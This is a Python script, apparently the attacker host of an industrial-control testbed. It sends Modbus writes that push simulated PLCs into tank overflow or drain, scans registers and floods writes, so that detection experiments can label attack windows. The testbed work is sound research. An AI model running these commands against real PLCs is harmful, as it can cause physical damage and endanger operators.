"""Attacker host for the EAAI testbed.

Launches one controlled attack against one PLC, from the foothold on the
control network (10.77.0.66). Attacks are legitimate test traffic against our
own simulated PLCs on an isolated Docker network; nothing leaves the VM.

Attack types:
  setpoint   : raise the high setpoint so the pump overfills the tank (-> HH)
  pump_on    : force manual mode + pump on (fast overflow -> HH)
  pump_off   : force manual mode + pump off (drain -> LL)
  scan       : read sweep across many addresses/units (reconnaissance)
  flood      : rapid writes (noisy manipulation)
Each run prints a JSON line with start/stop times so the experiment harness can
label the window.
"""
import asyncio
import json
import os
import sys
import time

from modbus import ModbusClient, ModbusError

TARGET = os.environ.get("TARGET", "10.77.0.11")
ATTACK = os.environ.get("ATTACK", "setpoint")


async def do_setpoint(c):
    await c.write_registers(0, [950, 990])          # sp_low high too, so pump stays on

async def do_pump_on(c):
    await c.write_coil(2, 1)                          # manual mode
    await c.write_coil(0, 1)                          # pump on
    for _ in range(20):                              # hold it on against operator corrections
        await asyncio.sleep(3)
        await c.write_coil(2, 1); await c.write_coil(0, 1)

async def do_pump_off(c):
    await c.write_coil(2, 1)
    await c.write_coil(0, 0)
    for _ in range(40):
        await asyncio.sleep(3)
        await c.write_coil(2, 1); await c.write_coil(0, 0)

async def do_scan(c):
    for unit in range(1, 6):
        c.unit = unit
        for addr in range(0, 64, 8):
            for fc in ("read_holding", "read_input", "read_coils"):
                try:
                    await getattr(c, fc)(addr, 4)
                except ModbusError:
                    pass
            await asyncio.sleep(0.05)
    c.unit = 1

async def do_flood(c):
    for i in range(200):
        try:
            await c.write_register(1, 900 + (i % 100))
        except ModbusError:
            pass
        await asyncio.sleep(0.05)


ATTACKS = {"setpoint": do_setpoint, "pump_on": do_pump_on, "pump_off": do_pump_off,
           "scan": do_scan, "flood": do_flood}


async def main():
    c = ModbusClient(TARGET)
    rec = {"event": "attack", "type": ATTACK, "target": TARGET, "src": "10.77.0.66"}
    rec["t_start"] = time.time()
    print(json.dumps(rec), flush=True)
    try:
        await ATTACKS[ATTACK](c)
        rec["status"] = "ok"
    except Exception as exc:                          # noqa: BLE001  (report, do not crash the run)
        rec["status"] = f"error:{exc!r}"
    finally:
        await c.close()
    rec["t_end"] = time.time()
    print(json.dumps({k: rec[k] for k in ("event", "type", "target", "src", "t_start", "t_end", "status")}), flush=True)


if __name__ == "__main__":
    if len(sys.argv) > 1:
        ATTACK = sys.argv[1]
    if len(sys.argv) > 2:
        TARGET = sys.argv[2]
    asyncio.run(main())
